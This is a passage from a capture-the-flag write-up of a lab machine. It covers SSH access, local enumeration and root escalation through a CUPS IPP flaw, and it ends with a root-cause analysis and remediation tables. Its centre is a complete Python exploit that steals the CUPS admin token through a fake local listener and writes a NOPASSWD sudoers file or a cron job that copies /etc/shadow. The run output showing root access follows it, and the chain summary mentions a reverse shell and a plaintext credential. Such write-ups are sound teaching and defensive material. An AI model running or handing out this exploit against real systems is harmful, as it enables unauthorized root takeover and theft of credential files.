- Data-at-rest exploitation: this is a real-world simulation of a data leak. The developer did the right thing by encrypting the password in the database (defense in depth). But because we've already taken over the server and can read the .env file (where the encryption key is stored), that encryption becomes pointless. This teaches us that no matter how strong the encryption, if the key is stored in the same place as the data, the system is still vulnerable.


```text
aporter@portal:~$ id
uid=1001(aporter) gid=1001(aporter) groups=1001(aporter)
aporter@portal:~$ whoami
aporter
aporter@portal:~$ ls -la
total 28
drwxr-x--- 3 aporter aporter 4096 Sep 23 13:14 .
drwxr-xr-x 3 root    root    4096 Sep 23 13:14 ..
drwx------ 2 aporter aporter 4096 Sep 23 13:14 .cache
-rw-r--r-- 1 aporter aporter  807 Mar 31  2024 .profile
-rw-r----- 1 aporter aporter   33 Nov 28 10:35 user.txt
aporter@portal:~$ cat user.txt
<redacted>
```
- We got an SSH shell as aporter and grabbed the user flag!!!

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
Standard enumeration that reads the .env config file leaks important data like CRAFT_SECURITY_KEY and CRAFT_DB_PASSWORD, which we can use to read the database config from the htbairways_settings table in the Craft CMS database, where there's a data leak in mailRelayPassword. Since we have the key, we can use it to decrypt and produce a password we can use to access SSH.

#### Step 8 — Local Enumeration & Privilege Escalation
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find a privesc factor after getting user access, to get root access

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
aporter@portal:~$ ps aux | grep root
aporter@portal:~$ ss -tlnp
aporter@portal:~$ dpkg -l | grep cups
```
- The point is to look for processes connected to root, check what ports and services are running, and fingerprint the version of the service we found.

```python
#!/usr/bin/env python3
import gzip
import socket
import struct
import subprocess
import sys
import threading
import time

# Target and attacker configuration
ATTACKER = "aporter"
CAPTURE_HOST, CAPTURE_PORT = "127.0.0.1", 9189
IPP_HOST, IPP_PORT = "127.0.0.1", 631

# IPP (Internet Printing Protocol) Tags & Operations constants
T_OP, T_PRINTER, T_END = 0x01, 0x04, 0x03
T_INT, T_BOOL, T_NAME, T_KEYWORD = 0x21, 0x22, 0x42, 0x44
T_URI, T_CHARSET, T_LANG, T_MIME = 0x45, 0x47, 0x48, 0x49
OP_PRINT_JOB, OP_RESUME_PRINTER = 0x0002, 0x0011
OP_ADD_MODIFY_PRINTER, OP_ACCEPT_JOBS, OP_CREATE_LOCAL_PRINTER = 0x4003, 0x4008, 0x4028

# --- Helper functions for crafting IPP packets ---
def a(tag, name, val):
    n, v = name.encode(), val.encode()
    return bytes([tag]) + struct.pack(">H", len(n)) + n + struct.pack(">H", len(v)) + v

def ab(name, val):
    return a_raw(T_BOOL, name, b"\x01" if val else b"\x00")

def a_raw(tag, name, v):
    n = name.encode()
    return bytes([tag]) + struct.pack(">H", len(n)) + n + struct.pack(">H", len(v)) + v

def req(op, rid, oa, pa=None, doc=b""):
    p = bytearray(struct.pack(">BBHI", 2, 0, op, rid))
    p.append(T_OP)
    for x in oa:
        p.extend(x)
    if pa:
        p.append(T_PRINTER)
        for x in pa:
            p.extend(x)
    p.append(T_END)
    p.extend(doc)
    return bytes(p)

def post(res, body, auth=None, timeout=4.0):
    h = [f"POST {res} HTTP/1.1", f"Host: {IPP_HOST}:{IPP_PORT}", "Content-Type: application/ipp",
         f"Content-Length: {len(body)}", "Connection: close"]
    if auth:
        h.append(f"Authorization: Local {auth}")
    r = ("\r\n".join(h) + "\r\n\r\n").encode("latin1") + body
    with socket.create_connection((IPP_HOST, IPP_PORT), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(r)
        buf = bytearray()
        while b"\r\n\r\n" not in buf:
            c = s.recv(65536)
            if not c:
                break
            buf.extend(c)
        hh, _, rest = bytes(buf).partition(b"\r\n\r\n")
        cl = 0
        for ln in hh.split(b"\r\n"):
            if ln.lower().startswith(b"content-length:"):
                cl = int(ln.split(b":", 1)[1].strip())
        pl = bytearray(rest)
        while len(pl) < cl:
            c = s.recv(65536)
            if not c:
                break
            pl.extend(c)
        sl = hh.split(b"\r\n", 1)[0].split()
        return (int(sl[1]) if len(sl) > 1 else 0), bytes(pl[:cl] if cl else pl)

def st(p):
    return struct.unpack(">H", p[2:4])[0] if len(p) >= 4 else -1

def common():
    return [a(T_CHARSET, "attributes-charset", "utf-8"),
            a(T_LANG, "attributes-natural-language", "en"),
            a(T_NAME, "requesting-user-name", ATTACKER)]

def admin(tok, op, rid, name, pa=None):
    c, p = post("/admin/", req(op, rid, common() + [a(T_URI, "printer-uri",
               f"ipp://localhost:631/printers/{name}")], pa), auth=tok)
    return c, st(p)

def print_job(name, rid, payload):
    c, p = post(f"/printers/{name}", req(OP_PRINT_JOB, rid,
               common() + [a(T_URI, "printer-uri", f"ipp://localhost:631/printers/{name}"),
                           a(T_MIME, "document-format", "application/vnd.cups-raw"),
                           a(T_KEYWORD, "compression", "gzip"),
                           a(T_NAME, "job-name", "pwn")], doc=gzip.compress(payload)))
    return c, st(p)

# --- Fake server to steal the CUPS token ---
class Cap(threading.Thread):
    def __init__(self, port):
        super().__init__(daemon=True)
        self.port, self.token = port, None

    def run(self):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind((CAPTURE_HOST, self.port))
            s.listen(5)
            s.settimeout(0.2)
            end = time.time() + 25
            while time.time() < end and not self.token:
                try:
                    c, _ = s.accept()
                except socket.timeout:
                    continue
                with c:
                    d = b""
                    c.settimeout(5)
                    while b"\r\n\r\n" not in d:
                        x = c.recv(4096)
                        if not x:
                            break
                        d += x
                    tok = None
                    for ln in d.decode("latin1", "replace").splitlines():
                        if ln.lower().startswith("authorization: local "):
                            tok = ln.split(None, 2)[2]
                    if tok:
                        self.token = tok
                        # Reply with 200 OK once we've got the token
                        ipp = (b"\x02\x00\x00\x00\x00\x00\x00\x01\x01"
                               b"\x47\x00\x12attributes-charset\x00\x05utf-8"
                               b"\x48\x00\x1battributes-natural-language\x00\x02en\x03")
                        c.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/ipp\r\nContent-Length: "
                                   + str(len(ipp)).encode() + b"\r\nConnection: close\r\n\r\n" + ipp)
                    else:
                        # Bait CUPS into sending the token with an HTTP 401
                        c.sendall(b"HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Local trc=\"y\"\r\n"
                                  b"Content-Length: 0\r\nConnection: close\r\n\r\n")

# --- Arbitrary File Write function ---
def drop(tok, tag, path, payload, tries=12):
    for i in range(tries):
        name = f"{tag}{i}{time.time_ns() % 100000}"
        c, s = admin(tok, OP_ADD_MODIFY_PRINTER, 100 + i, name, [
            a(T_URI, "device-uri", f"file://{path}"),
            a(T_NAME, "printer-name", name),
            a(T_NAME, "ppd-name", "raw"),
            ab("printer-is-temporary", False),
            ab("printer-is-accepting-jobs", True),
            a_raw(T_INT, "printer-state", struct.pack(">i", 3)),
        ])
        admin(tok, OP_ACCEPT_JOBS, 300 + i, name)
        admin(tok, OP_RESUME_PRINTER, 400 + i, name)
        pc, ps = print_job(name, 500 + i, payload)
        print(f"    [{tag}] queue add 0x{s:04x} / print HTTP {pc} 0x{ps:04x}", flush=True)
        time.sleep(1.0)

def is_root():
    r = subprocess.run(["sudo", "-n", "/bin/sh", "-c", "id"], capture_output=True, text=True)
    return r.returncode == 0, (r.stdout + r.stderr).strip()

# --- Main Execution ---
def main():
    # 1. Run the listener to steal the token
    cap = Cap(CAPTURE_PORT)
    cap.start()
    time.sleep(0.4)
    
    # 2. Trigger CUPS to contact our fake listener
    body = req(OP_CREATE_LOCAL_PRINTER, 3,
               common() + [a(T_URI, "printer-uri", "ipp://localhost:631/")],
               [a(T_NAME, "printer-name", "tokenleak"),
                a(T_URI, "device-uri", f"ipp://{CAPTURE_HOST}:{CAPTURE_PORT}/ipp/print")])
    raw = (f"POST / HTTP/1.1\r\nHost: {IPP_HOST}:{IPP_PORT}\r\nContent-Type: application/ipp\r\n"
           f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n").encode("latin1") + body
    s = socket.create_connection((IPP_HOST, IPP_PORT), timeout=4)
    s.sendall(raw)
    s.settimeout(2)
    try:
        s.recv(4096)
    except Exception:
        pass
    s.close()
    
    cap.join(timeout=20)
    if not cap.token:
        print("[-] no token"); return 1
    tok = cap.token
    print("[+] Local token:", tok, flush=True)

    # 3. Use the token to write into /etc/sudoers.d/
    print("[*] step 1: write sudoers fragment", flush=True)
    drop(tok, "sw", "/etc/sudoers.d/aporter-pwn",
         f"{ATTACKER} ALL=(ALL) NOPASSWD: ALL\n".encode())
    ok, out = is_root()
    print(f"[*] sudo -n id -> rc_ok={ok} :: {out}", flush=True)
    if ok:
        print("[+] ROOT via sudoers", flush=True)
        return 0

    # 4. Fallback: if sudoers fails, write to a cronjob
    print("[*] step 2: fallback /etc/cron.d", flush=True)
    drop(tok, "cw", "/etc/cron.d/aporter-pwn",
         f"* * * * * root cp /etc/shadow /tmp/shadow-{ATTACKER} 2>/dev/null; chmod 644 /tmp/shadow-{ATTACKER}\n".encode())
    print("[*] waiting up to 90s for cron...", flush=True)
    for _ in range(90):
        ok, out = is_root()
        if ok:
            print("[+] ROOT via cron", flush=True)
            return 0
        if subprocess.run(["test", "-f", f"/tmp/shadow-{ATTACKER}"]).returncode == 0:
            print("[+] cron payload executed (root-owned /tmp/shadow-%s)" % ATTACKER, flush=True)
            return 0
        time.sleep(1)
    print("[-] no root yet", flush=True)
    return 1

if __name__ == "__main__":
    sys.exit(main())
```
- What's actually happening in this exploit, in simple terms:
SIMPLE ANALOGY: "The Naive Warehouse Manager"
Imagine the CUPS service (running as ROOT / the system's "god mode") as a Warehouse Manager who's very powerful but a bit "naive" and obedient to protocol.

Rule 1: Anyone (even a regular staffer like aporter) can register a "New Device" (Printer) into the warehouse.
  
Rule 2: If that New Device asks for a "VIP Access Card" (Admin Token) for syncing, the Warehouse Manager will hand it over because he thinks it's standard procedure.

Rule 3: Whoever holds the "VIP Access Card" can tell the Warehouse Manager to place a "Document" (File) in any room, including the Secret Vault (/etc/sudoers.d/).

This exploit.py script is basically an automation of that trick (system-level social engineering).


> What the script runs covers 3 acts of the CUPS exploit:

- ACT 1: Setting the Trap
    Function in the script: class Cap(threading.Thread)
    What happens? The script opens a "fake shop" (server listener) at local address 127.0.0.1 port 9189. This shop pretends to be a printer.
    The trick: when CUPS reaches out to this fake shop to say hi to the new printer, the fake shop replies with an error message: "HTTP 401 Unauthorized. I'm locked, please show your VIP Access Card (Token)!" (Header: WWW-Authenticate: Local trc="y").

-  ACT 2: Stealing the Vault Key (The Token Leak)
    Function in the script: the beginning of def main()
    What happens? The script tells CUPS: "Hey CUPS, please add a new printer, its address is at my fake shop (port 9189) okay?".
    Result: Naive CUPS will contact port 9189. Our fake shop refuses and asks for the Token. CUPS, thinking this is a normal printer-to-printer sync procedure, leaks its secret Admin Token across the network. Our fake shop captures that token (self.token = tok).
    Current status: we (user aporter) now hold CUPS's VIP Access Card (Admin Token).

-  ACT 3: Writing the Magic Letter (Arbitrary File Write)
    Function in the script: def drop(tok, tag, path, payload, tries=12)
    What happens? Now that we have the Admin Token, we can tell CUPS (running as ROOT) to do pretty much anything.
    The trick: we tell CUPS to create another printer, but this time its address (device-uri) isn't a physical machine, it's a system file: file:///etc/sudoers.d/aporter-pwn.
    Payload (the "print job"): we send a "print job." But instead of printing ink onto paper, we tell CUPS to "print" (write) this magic text into that file:
    aporter ALL=(ALL) NOPASSWD: ALL
    Result: because CUPS is ROOT, the file /etc/sudoers.d/aporter-pwn gets created with root privileges. The user aporter is now officially recognized by the system as a user who can become ROOT without a password.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
root           1  0.0  0.3  21968 13132 ?        Ss   10:34   0:03 /sbin/init
root          53  0.0  0.4  50356 17072 ?        Ss   10:34   0:01 /usr/lib/systemd/systemd-journald
root         112  0.0  0.1  24396  6552 ?        Ss   10:34   0:00 /usr/lib/systemd/systemd-udevd
root         280  0.0  0.0   7224  2688 ?        Ss   10:35   0:00 /usr/sbin/cron -f -P
root         281  0.0  0.1  19152  6692 ?        Ss   10:35   0:00 /usr/sbin/cupsd -f
root         289  0.0  0.9 242756 37960 ?        Ss   10:35   0:02 php-fpm: master process (/etc/php/8.3/fpm/php-fpm.conf)
root         314  0.0  0.2  18020  8636 ?        Ss   10:35   0:00 /usr/lib/systemd/systemd-logind
root         340  0.0  0.3 468600 13248 ?        Ssl  10:35   0:00 /usr/libexec/udisks2/udisksd
root         348  0.0  0.2  12024  8212 ?        Ss   10:35   0:00 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
root         355  0.0  0.0  11160  2108 ?        Ss   10:35   0:00 nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
root         374  0.0  0.0   6148  2112 pts/0    Ss+  10:35   0:00 /sbin/agetty -o -p -- \u --noclear --keep-baud - 115200,38400,9600 linux
root        1439  0.0  0.2  14968 10668 ?        Ss   14:01   0:00 sshd: aporter [priv]
aporter     1677  0.0  0.0   7076  2116 pts/2    S+   14:20   0:00 grep --color=auto root

State    Recv-Q   Send-Q     Local Address:Port     Peer Address:Port  Process  
LISTEN   0        4096             0.0.0.0:22            0.0.0.0:*              
LISTEN   0        511              0.0.0.0:80            0.0.0.0:*              
LISTEN   0        4096           127.0.0.1:631           0.0.0.0:*              
LISTEN   0        80             127.0.0.1:3306          0.0.0.0:*              
LISTEN   0        4096       127.0.0.53%lo:53            0.0.0.0:*              
LISTEN   0        4096          127.0.0.54:53            0.0.0.0:*              
LISTEN   0        4096                [::]:22               [::]:*              
LISTEN   0        511                 [::]:80               [::]:*              
LISTEN   0        4096               [::1]:631              [::]:*

ii  libcups2t64:amd64                 2.4.7-1.2ubuntu7.14                              amd64        Common UNIX Printing System(tm) - Core library
```
- Here we found the privesc factor through a service called CUPS, version 2.4.7
- This version is highly vulnerable to a CUPS Admin Token Leak and Arbitrary File Write.

Run exploit.py and get access as Root, then grab the root flag
```bash
aporter@portal:/tmp$ wc -l exploit.py
219 exploit.py
aporter@portal:/tmp$ python3 exploit.py
[+] Local token: <redacted>
[*] step 1: write sudoers fragment
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
    [sw] queue add 0x0000 / print HTTP 200 0x0000
[*] sudo -n id -> rc_ok=True :: uid=0(root) gid=0(root) groups=0(root)
[+] ROOT via sudoers
aporter@portal:/tmp$ sudo -n /bin/bash -p
root@portal:/tmp# whoami
root
root@portal:/tmp# cat /root/root.txt
<redacted>
```
- PWNED!!!

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
In pentesting it's crucial to look for processes running as root and find the relationships between users. In this phase we proved the CUPS service is affected by a Logic Flaw in the IPP (Internet Printing Protocol) that turns the "print a document" feature into an Arbitrary File Write weapon with ROOT privileges.

### Exploit / Solver Script (full chain summary)

```text
Short chain from start to finish (see the full script per step above):
1. RDP contractor:Contractor2026! -> sudo su -> enable wlan2/wlan3
2. Sniff wlan3 (monitor mode) -> capture jenny:<redacted>
3. Login /admin Craft CMS -> rce.py (Yii Gadget Chain) -> reverse shell www-data
4. cat .env -> grab CRAFT_SECURITY_KEY -> decryptByKey() -> <redacted>
5. ssh aporter@target -> user.txt
6. exploit.py (CUPS IPP token leak) -> write /etc/sudoers.d/aporter-pwn -> sudo -n /bin/bash -p -> root.txt
```

## 5. Failed Attempts & Lessons Learned

| Attempt | Why it failed | Lesson |
|---|---|---|
| Logging in with `admin:admin` on the `/miles` panel | Login succeeded but gave no escalation path whatsoever — pure dead end | Common credentials are still worth a quick try early on, but don't force it if it doesn't open a new path |
| Cracking the bcrypt hash for `admin` extracted via Blind SQLi | High bcrypt cost factor, wasted a lot of time with no result — rabbit hole | Once you find a faster RCE path (Yii Gadget Chain), there's no need to force the slower cracking route; validate a value is realistic before going all-in |
| Manually decrypting `mailRelayPassword` in Python (guessing cipher mode/IV/padding) | Prone to guessing the wrong AES mode, IV, and PKCS7 padding | If the target application has a native decryption function (`$app->getSecurity()->decryptByKey()`), use it — faster and 100% accurate compared to reinventing cryptography yourself |

## 6. Root Cause

There are three layers of failure stacked on top of each other in this box:

1. **Unencrypted open Wi-Fi** on the "HTB International WiFi" network means all HTTP traffic — including the `/miles/login.php` login form — can be sniffed by anyone within signal range.
2. **A vulnerable version of Craft CMS**, affected by two flaws at once: Blind SQL Injection on `ElementSearchController` (CVE-2026-31858, not yet patched to 5.9.9) and Remote Code Execution via a Yii Gadget Chain on `AttributeTypecastBehavior` (similar to CVE-2026-25498 / GHSA-qrgm-p9w5-rrfw), which lets an authenticated user smuggle in a malicious object configuration.
3. **Secrets stored right next to their own key** — `CRAFT_SECURITY_KEY` sitting in `.env`, readable the moment RCE is achieved, making the encrypted database password pointless — and a **vulnerable CUPS version (CVE-2026-34990)** that can be tricked into leaking its local admin token to a third-party listener, which is then used to write an arbitrary file as root.

**Real-world equivalent:** This pattern closely mirrors real incidents in OT/industrial environments (airports included), where a rushed-out "guest"/operational Wi-Fi network with no encryption becomes the initial entry point, followed by a chain of internal CMS/application vulnerabilities (as repeatedly reported in Craft CMS advisories and GHSAs throughout 2026) and a system-service vulnerability like CUPS (CVE-2026-34990, published April 2026) as the follow-up escalation path — showing that one small oversight at the edge (a wireless network) can snowball into full root takeover.

## 7. How to Prevent It (Defense Perspective)

### Remediation Recommendations

| Priority | Fix | Type | Effort |
|---|---|---|---|
| [CRITICAL] Immediate | Enable WPA2/WPA3 on all operational SSIDs, including "HTB International WiFi"; enforce end-to-end HTTPS for login forms (`/miles/login.php`) | Fix | Low |
| [CRITICAL] Immediate | Update Craft CMS to the latest version (≥ 5.9.9 for the SQLi, and the patched version for the Yii Gadget Chain RCE) | Fix | Low |
| [CRITICAL] Immediate | Update the `cups`/`cups-daemon` package to a version that fixes CVE-2026-34990 (local admin token coercion & arbitrary file write) | Fix | Low |
| [HIGH] Short-term | Don't store `CRAFT_SECURITY_KEY` on the same server as the encrypted data — move it to a separate secret manager (Vault/KMS) | Hardening | Medium |
| [HIGH] Short-term | Restrict access to the CUPS admin interface (`/admin/`) to localhost only when genuinely needed, and disable `cups-browsed`/auto-discovery if unused | Hardening | Medium |
| [MEDIUM] Long-term | Implement network segmentation: the contractor workstation shouldn't have a direct path to any additional operational network without approval & monitoring | Architecture | High |
| [MEDIUM] Long-term | WAF rule to detect the `as <behavior>` / `on *` keys in JSON payloads sent to Craft CMS admin endpoints | Process | Medium |

**Secure code example (secret storage mitigation):**
```bash
# Before (vulnerable) — the encryption key & encrypted data live on the same server
CRAFT_SECURITY_KEY=<redacted>   # in .env, readable if RCE is achieved

# After (safer) — the key is pulled from an external secret manager at runtime
CRAFT_SECURITY_KEY=$(vault kv get -field=craft_security_key secret/craft-cms)
```

## 8. Key Takeaways

- ✅ Open Wi-Fi + plaintext HTTP = a deadly combo for credential sniffing, even if you only grab 1 packet
- ✅ Don't give up too fast on one path (Blind SQLi) if it turns out to be a rabbit hole — always check for other nearby flaws (Yii Gadget Chain RCE)
- ✅ If the target app has a native decrypt function, use it instead of reverse-engineering the cryptography yourself
- ✅ `.env` is a treasure chest — always check it as soon as you land RCE, especially for a `SECURITY_KEY`
- ✅ A "naive" CUPS can be tricked into leaking an admin token via a fake listener — a classic logic flaw in the IPP protocol
- ✅ Full attack chain: Open Wi-Fi Sniffing → Craft CMS RCE → Secrets Leak → CUPS Privesc → Root

## 9. Short Timeline

| Time (relative) | Activity |
|---|---|
| 00:00 | Started nmap scan, found ports 22 & 3389 |
| 00:05 | Logged into RDP with `contractor`, checked `ip a`, found wlan2/wlan3 down |
| 00:10 | Enabled wlan2, scanned, found SSID "HTB International WiFi" (open) |
| 00:15 | Tried logging into `/miles` with `admin:admin` — dead end |
| 00:20 | Monitor mode on wlan3, sniffed for 120 seconds, got `jenny:<redacted>` |
| 00:30 | Logged into Craft CMS `/admin`, fingerprinted version 5.9.8, tried Blind SQLi (CVE-2026-31858) |
| 00:50 | Blind SQLi succeeded in extracting the admin hash, but cracking it became a rabbit hole |
| 01:00 | Ran `rce.py` (Yii Gadget Chain) → `www-data` reverse shell |
| 01:10 | Read `.env`, decrypted `mailRelayPassword` → `<redacted>` |
| 03:51 (≈14:01) | SSH'd in as `aporter`, grabbed `user.txt` |
| 04:10 (≈14:20) | Local enumeration, found vulnerable CUPS 2.4.7 |
| 04:20 | Ran `exploit.py` (CUPS IPP token leak), `sudo -n /bin/bash -p` → `root.txt` 🏁 |

## References

1. GitHub Security Advisory. *Craft CMS vulnerable to Blind SQL Injection via `ElementSearchController`*. CVE-2026-31858. 2026. https://nvd.nist.gov/vuln/detail/CVE-2026-31858 — accessed 2026-11-28
2. GitHub Security Advisory. *Craft CMS vulnerable to potential authenticated RCE via malicious attached Behavior (`AttributeTypecastBehavior`)*. GHSA-qrgm-p9w5-rrfw / CVE-2026-25498. 2026. https://osv.dev/vulnerability/GHSA-qrgm-p9w5-rrfw — accessed 2026-11-28
3. OpenPrinting / NVD. *CUPS: Local print admin token disclosure & arbitrary root file write via temporary printers*. CVE-2026-34990. 2026. https://nvd.nist.gov/vuln/detail/cve-2026-34990 — accessed 2026-11-28
4. OWASP. *OWASP Top 10 — Cryptographic Failures & Security Misconfiguration*. https://owasp.org/Top10/ — accessed 2026-11-28
5. Related CWE / techniques: CWE-89 (SQL Injection), CWE-470 (Unsafe Reflection / Gadget Chain), CWE-287 (Improper Authentication), CWE-319 (Cleartext Transmission of Sensitive Information)
